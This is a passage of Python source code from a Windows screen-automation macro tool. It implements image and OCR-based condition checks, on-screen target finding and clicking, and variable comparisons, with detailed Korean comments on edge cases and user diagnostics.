        with self.lock:
            if not (0 <= cycle_index < len(self.cycles)):
                return None
            aid = self._create_action_entry(action_type, coords)
            steps = self.cycles[cycle_index].setdefault("actions", [])
            steps.append(self._make_cycle_step(aid))
            return aid

    def update_action_coord(self, action_id, coord_index, new_x, new_y):
        with self.lock:
            if action_id in self.actions:
                action = self.actions[action_id]
                if 0 <= coord_index < len(action["coords"]):
                    action["coords"][coord_index] = (new_x, new_y)

    def update_action_coord_in_cycle(self, cycle_index, action_id, coord_index, new_x, new_y):
        with self.lock:
            if action_id in self.actions:
                action = self.actions[action_id]
                if 0 <= coord_index < len(action["coords"]):
                    action["coords"][coord_index] = (new_x, new_y)

    def _get_condition_images(self, cond):
        """Normalizes a condition's image data to a list, regardless of whether it was created
        before or after multi-image support: the new `images` list field wins if present/non-empty,
        else falls back to the legacy scalar `image_b64` (wrapped as a 1-element list) so save
        files/scripts from before this feature keep working with zero migration."""
        imgs = cond.get("images")
        if imgs:
            return imgs
        return [cond["image_b64"]] if cond.get("image_b64") else []

    @staticmethod
    def _positive_or_default(value, default):
        """0보다 큰 수만 통과시키고, 아니면 기본값으로 되돌린다.

        시간 값이 0이나 음수면 그 기능이 **아무 일도 하지 않는다** - 경과 시간이 처음부터
        한도를 넘어 있어서 첫 바퀴에 그냥 빠져나온다. 화면에는 액션이 그대로 있어서
        "왜 이것만 안 되지"로만 보인다(_loop_count_or_1과 같은 종류의 사고다).

        간격 값이 0이면 반대로 쉬지 않고 돈다 - CPU를 태우고, 찾으면 클릭까지 하는
        반복이라면 같은 자리를 초당 수십 번 누른다."""
        if isinstance(value, bool):
            return default
        try:
            number = float(value)
        except (TypeError, ValueError, OverflowError):
            return default
        if not math.isfinite(number) or number <= 0:
            return default
        return number

    @staticmethod
    def _usable_threshold(value, default=0.8):
        """쓸 수 있는 유사도(0.1~1.0)로 되돌린다.

        범위를 벗어나면 조건이 **조용히 거짓말을 한다**. 실측:
          - 0 이하: 화면에 없는 그림도 "찾았다"고 한다(모든 점수가 임계값 이상이라서).
            "버튼이 뜨면 누르기"가 버튼 없이도 매번 즉시 발동한다.
          - 1 초과: 화면에 **분명히 있는** 그림도 못 찾는다(유사도 최대가 1.0이라서).
            매크로가 영원히 기다린다.
        어느 쪽도 화면에 표시가 없어서, 사용자는 이미지를 다시 찍고 각도를 바꿔가며
        시간을 쓴다 - 정작 원인은 숫자 한 칸이다.

        서버도 저장할 때 같은 확인을 하지만(_threshold_or_default), 여기서 한 번 더 보는
        이유는 **값이 들어오는 길이 그것만이 아니기** 때문이다: .ams 스크립트는
        script_format이 직접 파싱해 서버를 거치지 않고, 예전에 저장한 파일도 마찬가지다.
        값이 실제로 쓰이는 자리에서 막는 것이 확실하다.

        위 한계가 1.0이 아니라 0.999인 이유: OpenCV의 유사도는 float32라, **픽셀까지
        똑같은 그림**도 정확히 1.0이 아니라 0.99999976이 나온다(실측). 그래서 화면에서
        고를 수 있는 최대값인 100%로 두면 자기 자신조차 못 찾는다 - 사용자가 "가장
        엄격하게"를 고른 결과가 "아무것도 안 걸림"이 되면 안 된다. 0.999는 눈에 보이게
        다른 그림은 여전히 걸러낸다.

        저장은 1.0까지 그대로 둔다(_threshold_or_default) - 화면에는 사용자가 고른
        값이 그대로 보여야 하기 때문이다. 느슨하게 보는 것은 견줄 때뿐이다."""
        try:
            number = float(value)
        except (TypeError, ValueError):
            return default
        if number != number:          # NaN
            return default
        return min(0.999, max(0.1, number))

    def _get_condition_texts(self, cond):
        """Same normalization as _get_condition_images, for text_target -> texts.

        찾을 글자에도 `${변수}`가 통한다 - "방금 읽어둔 주문번호가 화면에 뜰 때까지"처럼
        찾을 대상 자체가 실행할 때마다 달라지는 경우가 이 기능의 본래 쓰임이다.
        이미지 쪽에 같은 것이 없는 이유는 이미지는 글자가 아니라 픽셀이기 때문이다."""
        txts = cond.get("texts")
        if not txts:
            txts = [cond["text_target"]] if cond.get("text_target") else []
        label = cond.get("name") or ""
        return [self._expand_placeholders(t, label=label) for t in txts]

    def _dedupe_matches(self, matches, min_dist, size=None):
        """근접한 중복 매칭을 제거한다(비최대 억제). cv2.matchTemplate은 하나의 대상 주변
        수 픽셀에 걸쳐 임계값을 넘는 점을 여러 개 뱉으므로, 그대로 두면 같은 버튼을 수십 번
        클릭하게 된다. 점수 높은 순으로 훑으며, 이미 채택한 점에서 min_dist 안에 있는 점은
        같은 대상으로 보고 버린다. matches: [(x, y, score), ...] -> 걸러진 같은 형식 리스트.

        size(찾는 이미지의 너비, 높이)를 주면 가로·세로 모두 그 절반 안에서 **점수가 더 낮은** 점도 같은 대상으로 본다 -
        가로로 긴 입력란은 옆으로 조금 밀려도 기준을 넘어 한 칸을 네 번 눌렀다. 점수가 같으면 나란히 붙은 다른 대상이다."""
        kept = []
        for (x, y, score) in sorted(matches, key=lambda m: -m[2]):
            if all((x - kx) ** 2 + (y - ky) ** 2 >= min_dist ** 2
                   and not (size and self._weaker_overlap((x, y, score), (kx, ky, kept_score), size))
                   for (kx, ky, kept_score) in kept):
                kept.append((x, y, score))
        return kept

    @staticmethod
    def _weaker_overlap(match, kept, size):
        """match가 kept와 같은 대상을 비껴 찾은, 점수가 더 낮은 결과인가(size = 찾는 이미지의 너비, 높이)."""
        return (abs(match[0] - kept[0]) < size[0] / 2 and abs(match[1] - kept[1]) < size[1] / 2
                and match[2] < kept[2] - 0.01)

    def _find_all_matches(self, action):
        """"화면 인식 클릭"(find_click) 액션의 대상이 지금 화면 어디에 있는지 모두 찾아
        [(x, y, score), ...] 화면 절대 좌표를 점수 높은 순으로 돌려준다. 못 찾으면 빈 리스트.

        조건 평가(_evaluate_single_condition)와 달리 '있냐/없냐'가 아니라 '어디'가 필요하므로
        별도 경로다. 이미지는 cv2 다중 매칭 + 근접 중복 제거, 텍스트는 WinRT OCR의 단어별
        바운딩 박스(perform_ocr_boxes)를 써서 위치를 구한다. 검색 영역/이미지 목록/임계값은
        조건과 같은 필드(_get_condition_images/_get_condition_texts)를 그대로 재활용한다."""
        import cv2
        import numpy as np

        target_type = action.get("target_type", "image")
        # 모든 모니터를 담은 이미지 + 그 이미지의 원점(화면 좌표). 아래에서 나오는 매칭
        # 위치는 **이미지 픽셀 좌표**라, 클릭에 쓰려면 원점을 더해 화면 좌표로 되돌려야 한다.
        screenshot, _ox, _oy = self._grab_screen()
        origin = (_ox, _oy)
        raw_regions = action.get("search_regions", [])
        if raw_regions:
            regions = [r for r in (self._region_to_image(r, screenshot, origin)
                                   for r in raw_regions) if r]
            if not regions:
                self._warn_step(
                    "화면 인식 클릭의 검색 범위가 현재 화면 밖입니다",
                    ValueError(str(raw_regions)), once_key="findclick_region_oob")
                return []
        else:
            regions = [[0, 0, screenshot.width, screenshot.height]]

        matches = []

        if target_type == "image":
            threshold = self._usable_threshold(action.get("threshold", 0.8))
            best_similarity = 0.0
            # 이미지를 몇 장 넣었고 그중 몇 장을 실제로 읽었는지 센다. 이 둘이 어긋나면
            # "화면에 없다"가 아니라 "이미지 자체가 깨졌다"가 정답이다 - 사용자가 해야 할
            # 일이 완전히 다르다(다시 찍기 vs 임계값 낮추기).
            image_total = 0
            image_loaded = 0
            # 무늬 없는 이미지는 **못 읽은 것과 다르다.** 파일은 멀쩡히 읽혔고 다만 쓸 수가
            # 없는 것이다 - 사용자가 해야 할 일도 다르다(다시 등록 vs 다시 오리기). 한 칸에
            # 몰아 세면 진단이 "이미지가 깨졌습니다"라는 틀린 조언을 한다.
            image_flat = 0
            screen_gray_full = cv2.cvtColor(np.array(screenshot), cv2.COLOR_RGB2GRAY)
            for img_b64 in self._get_condition_images(action):
                image_total += 1
                try:
                    template = self._scale_template(template_gray(img_b64), action)
                except Exception as e:
                    self._warn_step(
                        f"🖼 '{action.get('name', '조건')}'의 이미지 한 장을 읽지 못했습니다", e,
                        once_key="cond_image:" + str(action.get("name") or id(action)))
                    continue
                image_loaded += 1
                if template_has_no_pattern(template):
                    # 조건 평가와 같은 사정이다(FLAT_TEMPLATE_STD 주석 참고). 여기서는
                    # 더 나쁘다 - '있냐 없냐'가 아니라 '어디냐'를 쓰기 때문에, 통과시키면
                    # 아무 자리나 눌러 버린다.
                    self._warn_step(
                        f"🖼 '{action.get('name', '화면 인식 클릭')}'의 이미지에 무늬가 없습니다"
                        f"(단색). 이대로는 화면의 모든 위치와 일치해 잘못된 위치를 클릭하게 되므로 "
                        f"이 이미지는 건너뜁니다 - 텍스트나 테두리가 포함되도록 다시 캡처해 주세요",
                        ValueError("flat template"),
                        once_key="findclick_flat_image:%s" % (action.get("name") or ""))
                    image_flat += 1
                    continue
                found = []
                th, tw = template.shape[:2]
                for r in regions:
                    x1, y1, x2, y2 = r
                    x1, y1 = max(0, int(x1)), max(0, int(y1))
                    x2, y2 = min(screenshot.width, int(x2)), min(screenshot.height, int(y2))
                    if x2 <= x1 or y2 <= y1:
                        continue
                    region_gray = screen_gray_full[y1:y2, x1:x2]
                    if th > region_gray.shape[0] or tw > region_gray.shape[1]:
                        continue
                    res = cv2.matchTemplate(region_gray, template, cv2.TM_CCOEFF_NORMED)
                    # 못 찾았을 때 "얼마나 가까웠는지"는 이미 res 안에 있다. 여기서 안 챙기면
                    # 버려지고, 사용자는 임계값을 낮춰야 할지 이미지를 다시 찍어야 할지 모른다.
                    try:
                        best_similarity = max(best_similarity, float(res.max()))
                    except Exception:
                        pass
                    ys, xs = np.where(res >= threshold)
                    for (ry, rx) in zip(ys, xs):
                        cx = x1 + int(rx) + tw // 2
                        cy = y1 + int(ry) + th // 2
                        found.append((cx, cy, float(res[ry, rx])))
                # 대상 하나당 근접 중복 제거(템플릿 크기의 절반을 최소 간격으로). 너비·높이로 보는 것은 **이 이미지의 결과끼리만** 한다 -
                # 긴 입력란을 함께 찾으면 그 너비 안에 있는 다른 이미지의 단추까지 빠졌다.
                min_dist = max(8, min(tw, th) // 2)
                peaks = self._dedupe_matches(found, min_dist, (tw, th))
                matches += [m for m in found if not any(self._weaker_overlap(m, k, (tw, th)) for k in peaks)]
                matches = self._dedupe_matches(matches, min_dist)
            self._last_find_diag = {
                "대상": "이미지",
                "요구 유사도": f"{float(threshold) * 100:g}%",
                "최고 탐지 유사도": f"{best_similarity * 100:.1f}%",
                "검색 범위": "지정한 영역" if raw_regions else "화면 전체",
            }
            # 넣어둔 이미지를 한 장도 못 읽었다면 화면을 아무리 봐도 못 찾는 게 당연하다.
            # 이때 "최고 탐지 유사도 0.0%"만 보여주면 사용자는 임계값을 낮추거나 이미지를
            # 다시 찍는다 - 둘 다 소용없다. 원인을 그대로 말해준다.
            if image_total and not image_loaded:
                self._last_find_diag = {
                    "대상": "이미지",
                    "문제": f"등록된 이미지 {image_total}장을 모두 읽지 못했습니다",
                    "해결 방법": "이미지 데이터가 깨졌습니다. 조건을 열어 이미지를 다시 등록하세요.",
                    "참고": "임계값을 낮추거나 화면을 변경해도 해결되지 않습니다",
                }
            elif image_total and image_flat >= image_loaded:
                # 읽히기는 다 읽혔는데 쓸 수 있는 것이 하나도 없다. "깨졌다"와 완전히
                # 다른 상황이라 할 일도 다르다 - 다시 등록이 아니라 다시 오리기다.
                self._last_find_diag = {
                    "대상": "이미지",
                    "문제": f"등록된 이미지 {image_flat}장에 무늬가 없습니다(단색)",
                    "해결 방법": "단색 조각은 화면 아무 데에나 맞아서 사용할 수 없습니다. "
                               "텍스트·테두리처럼 특징이 있는 위치가 들어가게 다시 지정해 주세요.",
                    "참고": "임계값을 낮춰도 해결되지 않습니다",
                }
            else:
                if image_total and image_loaded < image_total:
                    self._last_find_diag["읽지 못한 이미지"] = f"{image_total - image_loaded}장 / {image_total}장"
                if image_flat:
                    self._last_find_diag["무늬 없어 건너뛴 이미지"] = f"{image_flat}장 / {image_total}장"
        else:  # text
            targets = normalized_search_texts(
                self._get_condition_texts(action),
                on_blank=lambda raw: self._warn_step(
                    f"📝 '{action.get('name', '화면 인식 클릭')}'의 찾을 텍스트가 공백뿐이라 건너뜁니다"
                    f" - 모든 텍스트와 일치해 잘못된 위치를 클릭하게 됩니다",
                    ValueError(repr(raw)),
                    once_key=f"findclick_blank_text:{action.get('name') or ''}"))
            if targets:
                for r in regions:
                    x1, y1, x2, y2 = r
                    x1, y1 = max(0, int(x1)), max(0, int(y1))
                    x2, y2 = min(screenshot.width, int(x2)), min(screenshot.height, int(y2))
                    if x2 <= x1 or y2 <= y1:
                        continue
                    region_pil = screenshot.crop((x1, y1, x2, y2))
                    words = perform_ocr_boxes(region_pil)  # (text, wx, wy, ww, wh), 영역 기준 좌표
                    # 대상 텍스트가 여러 단어에 걸칠 수 있으므로(예: "다음 단계"), 한 단어씩
                    # 이어붙여 부분일치를 찾고, 걸린 단어들의 바운딩 박스를 합쳐 중심을 구한다.
                    #
                    # **이어붙이기는 인접한 단어끼리만 뜻이 있다.** 지금까지 이어붙인 글자의
                    # 끝이 대상의 앞부분이 아니라면, 뒤에 무엇을 더 붙여도 대상이 만들어지지
                    # 않는다. 이 확인이 없으면 시작 단어마다 화면 끝까지 이어붙이다가 저 멀리
                    # 있는 대상을 만나 **그 사이 모든 단어를 한 덩어리로** 잡는다.
                    #
                    # 실측(고치기 전): 왼쪽 위에 안내문 26단어, 오른쪽 아래 (925,712)에
                    # [확인] 버튼 하나뿐인 화면에서 "확인"을 찾게 하니 후보가 12개 나왔고,
                    # 그중 첫째(=가장 넓게 잡힌 것)의 중심이 (480,367)이었다 - 버튼에서
                    # 563px 떨어진 빈 공간이다. 점수가 전부 1.0이라 정렬해도 이것이 맨 앞에
                    # 남아, "가장 잘 맞는 하나를 클릭"이 바로 그 빈 곳을 눌렀다.
                    norm = [w[0].lower().replace(" ", "") for w in words]
                    n = len(words)
                    for target in targets:
                        for i in range(n):
                            acc = ""
                            for j in range(i, n):
                                if j > i and not _ocr_words_are_adjacent(words[j - 1], words[j]):
                                    break
                                acc += norm[j]
                                if target and target in acc:
                                    # 같은 말이 여러 곳이면 **낱말 그대로**인 곳을 먼저 누른다(4차 점검 A3):
                                    # "확인"을 찾을 때 위쪽 안내문의 "미확인"보다 [확인] 단추가 앞선다.
                                    score = 1.0 if acc == target else (0.95 if acc.startswith(target) else 0.9)
                                    group = words[i:j + 1]
                                    gx0 = min(w[1] for w in group)
                                    gy0 = min(w[2] for w in group)
                                    gx1 = max(w[1] + w[3] for w in group)
                                    gy1 = max(w[2] + w[4] for w in group)
                                    cx = x1 + int((gx0 + gx1) / 2)
                                    cy = y1 + int((gy0 + gy1) / 2)
                                    matches.append((cx, cy, score))
                                    break  # 이 시작 단어 i에 대한 일치 확정, 다음 i로
                                if not _tail_can_lead_to(acc, target):
                                    break  # 더 붙여도 대상이 안 나온다 - 다음 i로
                matches = self._dedupe_matches(matches, 12)
            self._last_find_diag = {
                "대상": "텍스트",
                "찾으려던 텍스트": ", ".join(self._get_condition_texts(action)) or "(없음)",
                "검색 범위": "지정한 영역" if raw_regions else "화면 전체",
            }
            # 못 찾은 이유가 화면이 아니라 PC 설정이면, 실패 보고서도 그걸 말해야 한다.
            # 안 그러면 사용자는 검색 범위를 넓히거나 글자를 고치는 헛수고를 한다.
            unreadable = self._warn_if_korean_unreadable(
                targets, f"화면 인식 클릭 '{action.get('name') or ''}'")
            if unreadable and not matches:
                self._last_find_diag["문제"] = "이 PC는 화면의 한글을 읽지 못합니다"
                self._last_find_diag["해결 방법"] = unreadable

        # 여기까지의 cx/cy는 전부 **캡처 이미지의 픽셀 좌표**다. 클릭에 쓰려면 가상 화면
        # 원점을 더해 화면 좌표로 되돌린다. 변환을 이 한 곳에서만 하는 이유: 위쪽 매칭
        # 코드가 이미지/텍스트 두 갈래에 흩어져 있어서, 각자 변환하게 두면 한쪽만 고치고
        # 빠뜨리기 쉽다(모니터 1개면 원점이 (0,0)이라 이 변환은 항등이다).
        matches = [(*self._image_point_to_screen(cx, cy, origin), score)
                   for (cx, cy, score) in matches]
        matches.sort(key=lambda m: -m[2])
        if matches:
            self._failure_screenshot = None
            self._failure_target_images = []
        else:
            # 실패한 그 순간의 화면이다. 나중에 다시 찍으면 이미 다른 화면이다.
            self._failure_screenshot = screenshot
            looks = self._look_hints(action)
            if looks and isinstance(self._last_find_diag, dict):
                self._last_find_diag["화면 설정"] = ", ".join(looks)       # 🎨 실패 카드에도(4차 점검 C6)
            try:
                self._failure_target_images = list(self._get_condition_images(action))
            except Exception:
                self._failure_target_images = []
        return matches

    def _matches_in_bound_window(self, matches, bg):
        """창에 연결된 사이클이면 찾은 곳 중 **그 창 안의 것만**. 하나도 없으면 그대로 돌려준다(누르기 직전 확인이 멈춘다).

        화면 전체에서 찾으므로 다른 창의 같은 글자가 먼저 뽑히면, 연결된 창에 맞는 대상이 있어도 멈췄다.
        '그 창 안'은 누르기 직전 확인(_guard_bound_input)과 같은 기준이다 - 그 프로그램이 따로 띄운 대화상자도 포함하고,
        비켜 줄 수 있는 RUNNIVE 창(실행 상태 바)이 덮은 자리도 그 창의 것으로 본다."""
        bound, rect = self._current_bound_hwnd, self._current_bound_window_rect
        if not bound or not matches:
            return matches

        def inside(x, y):
            in_rect = bool(rect) and rect[0] <= x < rect[2] and rect[1] <= y < rect[3]
            if bg:
                return in_rect          # 배경 입력은 창에 직접 보낸다 - 가려져 있어도 된다
            seen = window_utils.window_from_point(int(x), int(y))
            return (window_utils.same_program_window(seen, bound)
                    or in_rect and window_utils._window_pid(seen) == os.getpid())

        try:
            return [m for m in matches if inside(m[0], m[1])] or matches
        except Exception as exc:        # 창 정보를 못 읽었다 - 고를 근거가 없다(기존 동작)
            self._warn_step("연결된 창 확인 실패", exc, once_key="bound_input_guard")
            return matches

    def _find_click_do_clicks(self, action, bg, matches=None):
        """find_click의 '찾은 걸 클릭' 부분. matches를 안 주면 지금 한 번 스캔한다.
        click_mode에 따라 가장 잘 맞는 하나만/찾은 것 전부 클릭. 한 번 실행 모드와 지정 시간
        반복 모드가 이 로직을 공유한다. 아무것도 못 찾았으면 False를 돌려준다(클릭 안 함)."""
        if matches is None:
            matches = self._find_all_matches(action)
        if not matches:
            return False
        matches = self._matches_in_bound_window(matches, bg)
        click_mode = action.get("click_mode", "best")
        targets = matches if click_mode == "all" else matches[:1]
        if click_mode != "all" and len(matches) > 1 and matches[1][2] >= matches[0][2] - 0.02:
            # 같은 그림·글자가 여러 곳(표의 행마다 있는 '삭제' 등) - 가장 잘 맞는 하나를 누르지만 어느 것인지는 운이다.
            # 실행 끝의 '확인할 것'에 남긴다(4차 점검 A3). 같은 액션은 한 실행에 한 번만.
            noted = getattr(self, "_ambiguous_noted", None)
            if not isinstance(noted, set):
                noted = self._ambiguous_noted = set()
            key = action.get("name") or id(action)
            if key not in noted:
                noted.add(key)
                self._note_run_issue(
                    "warn", "ambiguous_target",
                    f"'{action.get('name') or '화면 인식 클릭'}': 같은 대상이 {len(matches)}곳에 있어 가장 잘 맞는 하나를 "
                    "눌렀습니다 - 검색 범위를 정하면 확실해집니다", action=action)
        btn = action.get("click_button", "left")
        for (cx, cy, _score) in targets:
            if not self.is_running:
                break
            x, y = cx, cy
            if self.use_antiban:
                x, y = self._jittered_click_point(x, y)
            if bg:
                # 찾은 좌표는 화면 절대 좌표이므로, 배경 입력 client 좌표로 (cl,ct)를 뺀다.
                hwnd, cl, ct = bg
                self._send_input(window_utils.send_background_click, hwnd, int(x) - cl, int(y) - ct, button=btn)
            else:
                self._guard_bound_input((x, y))
                self._send_input(pyautogui.click, x=int(x), y=int(y), button=btn)
            if click_mode == "all":
                self._sleep_with_check(0.05, False)  # 다중 클릭 사이 짧은 간격
        return True

    def _evaluate_single_condition(self, cond, screenshot_pil, screen_text_full, origin=(0, 0), monitor_id=None):
        """`origin`은 screenshot_pil의 (0,0)이 화면 어디인지 - _capture_for_conditions가
        같이 돌려준 값을 그대로 넘긴다. 모니터 1개면 (0,0)이라 안 넘겨도 결과가 같다.
        `monitor_id`는 백그라운드 감시만 넘긴다 - 시간 조건의 '이 회차는 썼다'를 감시마다 따로 적는다."""
        is_detected = False
        c_type = cond.get("cond_type", "image")
        self._emit_metric(f"condition_{c_type}")
        # search_regions는 **화면 좌표**다. 이미지 좌표로 바꿔서 쓴다 - 보조 모니터가 주
        # 모니터 왼쪽/위에 있으면 가상 화면 원점이 음수라 둘이 어긋난다(모니터 1개면 같다).
        # 검색 범위는 화면을 보는 조건(이미지·글자)만의 것이다. 변수·시간·신호는 화면을 안 보므로 옛
        # 파일에 범위가 남아 있어도 보지 않는다 - 예전엔 배경 감시에서 다른 조건 때문에 화면을 찍은
        # 바퀴에, 화면 밖으로 밀린 범위 하나로 변수 조건이 늘 거짓이 됐다.
        raw_regions = cond.get("search_regions", []) if c_type in ("image", "text") else []
        if search_window_of(cond) is not None:
            # 🪟 그 창 안에서만 - 지금 그 창의 자리로 좁힌다. 창이 없으면 화면 전체로 넓히지 않고 '못 찾음'.
            raw_regions = self._search_window_regions(cond, raw_regions)
            if not raw_regions:
                return False
        if raw_regions and screenshot_pil:
            regions = [r for r in (self._region_to_image(r, screenshot_pil, origin)
                                   for r in raw_regions) if r]
            if not regions:
                # 지정한 영역이 전부 화면 밖이다(모니터를 뺐거나 배치가 바뀐 경우).
                # 전체 화면으로 넓히면 엉뚱한 곳에서 감지될 수 있으므로 "못 찾음"으로 둔다.
                self._warn_step(
                    f"조건 '{cond.get('name') or ''}'의 검색 범위가 현재 화면 밖입니다",
                    ValueError(str(raw_regions)), once_key=f"region_oob_{cond.get('name')}")
                return False
        elif screenshot_pil:
            regions = [[0, 0, screenshot_pil.width, screenshot_pil.height]]
        else:
            regions = []

        if c_type == "image" and screenshot_pil:
            import cv2
            import numpy as np

            match_mode = cond.get("match_mode", "any")
            images_b64 = self._get_condition_images(cond)
            if not images_b64:
                # Empty list must resolve to "not detected" for BOTH modes - all([]) is True in
                # Python (vacuous truth), which would otherwise make an emptied-out AND condition
                # silently behave as "always detected".
                is_detected = False
            else:
                results = []
                for img_b64 in images_b64:
                    template = self._scale_template(template_gray(img_b64), cond)

                    if template_has_no_pattern(template):
                        # 여기서 통과시키면 이 조건은 **화면 어디에서나 참**이 된다.
                        # "못 찾음"으로 두는 쪽이 낫다 - 조건이 일을 안 하는 것보다
                        # 안 걸리는 게 낫고, 무엇보다 왜 그런지 말해줄 수 있다.
                        self._warn_step(
                            f"🖼 조건 '{cond.get('name') or ''}'의 이미지에 무늬가 없습니다"
                            f"(단색). 이대로는 화면의 모든 위치와 일치해 찾지 못한 것으로 처리합니다 - "
                            f"텍스트나 테두리가 포함되도록 다시 캡처해 주세요",
                            ValueError("flat template"),
                            once_key="cond_flat_image:%s" % (cond.get("name") or ""))
                        results.append(False)
                        if match_mode == "all":
                            break
                        continue

                    found = False
                    for r in regions:
                        x1, y1, x2, y2 = r
                        x1, y1 = max(0, x1), max(0, y1)
                        x2, y2 = min(screenshot_pil.width, x2), min(screenshot_pil.height, y2)
                        if x2 <= x1 or y2 <= y1: continue

                        region_pil = screenshot_pil.crop((x1, y1, x2, y2))
                        region_cv2 = cv2.cvtColor(np.array(region_pil), cv2.COLOR_RGB2GRAY)

                        if template.shape[0] > region_cv2.shape[0] or template.shape[1] > region_cv2.shape[1]:
                            continue

                        res = cv2.matchTemplate(region_cv2, template, cv2.TM_CCOEFF_NORMED)
                        min_val, max_val, min_loc, max_loc = cv2.minMaxLoc(res)
                        if max_val >= self._usable_threshold(cond.get("threshold", 0.8)):
                            found = True
                            break
                    results.append(found)
                    if match_mode == "all" and not found: break  # AND: one miss already fails it
                    if match_mode != "all" and found: break       # OR: one hit already clinches it
                is_detected = all(results) if match_mode == "all" else any(results)
        elif c_type == "text" and screenshot_pil:
            match_mode = cond.get("match_mode", "any")
            targets = normalized_search_texts(
                self._get_condition_texts(cond),
                on_blank=lambda raw: self._warn_step(
                    f"📝 조건 '{cond.get('name') or ''}'의 찾을 텍스트가 공백뿐이라 건너뜁니다"
                    f" - 화면과 관계없이 항상 감지됩니다",
                    ValueError(repr(raw)),
                    once_key=f"cond_blank_text:{cond.get('name') or ''}"))
            self._warn_if_korean_unreadable(targets, f"텍스트 조건 '{cond.get('name') or ''}'")
            if not targets:
                is_detected = False  # same vacuous-truth guard as the image branch above
            else:
                # OCR each region at most once regardless of how many text targets there are -
                # perform_ocr is the expensive step here, so with N targets and M regions this
                # must stay O(M), not become O(M*N) by re-running OCR per target.
                # 낱말 시작 일치(word)는 띄어쓰기가 있는 원문으로 본다. 옛 조건(칸 없음)은 예전처럼 '포함'.
                text_match = cond.get("text_match") if cond.get("text_match") in TEXT_MATCH_MODES else "contains"
                region_texts = []
                for r in regions:
                    # tuple/list 어느 쪽으로 와도 같게 본다 - _region_to_image는 tuple을,
                    # 전체 화면 기본값은 list를 준다. 여기서 어긋나면 이미 떠 있는 전체
                    # 화면 OCR 결과를 못 쓰고 1.6초짜리 OCR을 한 번 더 돌린다.
                    if tuple(r) == (0, 0, screenshot_pil.width, screenshot_pil.height):
                        # Explicit regions skip full-screen OCR during capture.
                        if text_match == "word":
                            region_texts.append(self._ocr_full_screen_spaced(screenshot_pil))
                        else:
                            region_texts.append(self._ocr_full_screen(screenshot_pil)
                                                if raw_regions else screen_text_full)
                    else:
                        x1, y1, x2, y2 = r
                        x1, y1 = max(0, x1), max(0, y1)
                        x2, y2 = min(screenshot_pil.width, x2), min(screenshot_pil.height, y2)
                        if x2 <= x1 or y2 <= y1: continue
                        region_pil = screenshot_pil.crop((x1, y1, x2, y2))
                        self._emit_metric("ocr_calls")
                        spaced = perform_ocr(region_pil).lower()
                        region_texts.append(spaced if text_match == "word" else spaced.replace(" ", ""))

                results = []
                for target_text in targets:
                    found = any(text_appears(target_text, current_text, text_match)
                                for current_text in region_texts)
                    results.append(found)
                    if match_mode == "all" and not found: break
                    if match_mode != "all" and found: break
                is_detected = all(results) if match_mode == "all" else any(results)
        elif c_type == "variable":
            var_name = cond.get("var_name", "")
            var_op = cond.get("var_operator", "==")
            if self.dry_run:
                self._warn_rehearsal_stale_variable(cond, var_name)
            # 변수 → 실행 입력 순서로 찾는다(공용 값 조회기). 값은 형식 그대로다.
            found, current_raw = self._runtime_lookup(var_name)
            if not found:
                # A misspelled/deleted variable is not numeric zero. Treating it as zero made
                # `없는변수 == 0` silently fire its trigger, which is considerably worse than a
                # condition that stays false and explains why.
                self._warn_step(
                    f"변수 조건 '{cond.get('name') or ''}'이(가) 없는 변수 "
                    f"'{var_name}'을(를) 가리킵니다",
                    KeyError(var_name), once_key=f"condition_missing_variable:{var_name}")
                return False
            if var_op in ("empty", "not_empty"):
                # '파일이 없으면' 같은 흔한 조건 - 견줄 값 없이 묻는다. 예전엔 견줄 값을 비워 '같다'로 견줘야 했고
                # 목록에 '최근파일 ='처럼 끝이 비어 보였다(2026-11-09 처음 쓰는 사람 시험 r3a#16). 띄어쓰기만 있어도 빈 것.
                text = "" if current_raw is None else self.format_variable_value(current_raw)
                blank = not str(text).strip()
                is_detected = blank if var_op == "empty" else not blank
                return is_detected
            target_raw = cond.get("var_value", 0)
            # 견줄 값에도 `${변수}`가 통한다 - "이번에 읽은 값이 아까 읽은 값과 같은가"를
            # 조건 하나로 물을 수 있어야 한다. 글자일 때만 펼친다(숫자는 펼칠 것이 없다).
            # `${이름}` 하나뿐이면 글자로 펼치지 않고 형식 있는 값을 그대로 쓴다.
            if isinstance(target_raw, str):
                whole, typed = self._whole_placeholder_value(target_raw)
                target_raw = typed if whole else self._expand_placeholders(
                    target_raw, label=cond.get("name") or var_name)
            current_raw, target_raw = self._comparable_pair(current_raw, target_raw)

            # **둘 다 숫자로 읽히면 숫자로 견준다.** 한쪽이 글자 타입이라는 이유만으로
            # 문자열 비교로 넘기면, .ams나 AI가 쓴 조건에서 var_value가 "7"(글자)로 오고
            # 변수는 7.0(숫자)일 때 "7.0" != "7"이 되어 조용히 틀린 답을 낸다.
            def _as_number(value):
                if isinstance(value, bool):
                    return None
                if isinstance(value, (int, float)):
                    return float(value)
                if isinstance(value, str):
                    # 평범한 십진수만 - '007'·긴 주문번호·'1e3'은 글자로 견준다(plain_number).
                    return plain_number(value)
                return None

            current_num = _as_number(current_raw)
            target_num = _as_number(target_raw)
            # 포함 비교는 숫자여도 글자로 다뤄야 뜻이 통한다("123"이 "1234"를 포함).
            if current_num is not None and target_num is not None and var_op != "contains":
                current_raw, target_raw = current_num, target_num

            # 여기까지 와서 한쪽이라도 글자면 글자로 견준다. 예전처럼 float()으로 밀어붙이면
            # "확인"이라는 글자가 0.0이 되어, 서로 다른 글자가 전부 같은 값으로 보인다.
            #
            # **포함 비교는 양쪽이 다 숫자여도 글자로 다뤄야 한다.** 위에서 숫자 바꾸기만
            # 건너뛰어 두면, 둘 다 원래부터 숫자일 때는 아래 숫자 갈래로 내려가는데 거기엔
            # 포함 갈래가 없어서 **아무 말도 없이 거짓**이 됐다(주문번호 1234에 "23"이
            # 들어 있는지 묻는 평범한 조건이 영영 안 걸렸다).
            #
            # 글자로 바꿀 때는 사용자가 적었을 법한 모양을 쓴다 - str(1234.0)은 "1234.0"이라
            # "23"을 못 찾고, 3을 넣은 사용자는 "3.0"이 어디서 나왔는지 알 길이 없다.
            if (var_op == "contains" or isinstance(current_raw, str)
                    or isinstance(target_raw, str)):
                current_text = self.format_variable_value(current_raw)
                target_text = self.format_variable_value(target_raw)
                if var_op == "==": is_detected = current_text == target_text
                elif var_op == "!=": is_detected = current_text != target_text
                elif var_op == "contains":
                    if not target_text.strip():
                        # In Python every string contains "". Letting an empty UI field reach
                        # that rule made this condition silently true for every variable value.
                        self._warn_step(
                            f"변수 조건 '{cond.get('name') or var_name}'의 포함 비교값이 비어 있습니다",
                            ValueError("empty contains target"),
                            once_key=f"condition_empty_contains:{cond.get('name') or var_name}")
                        is_detected = False
                    else:
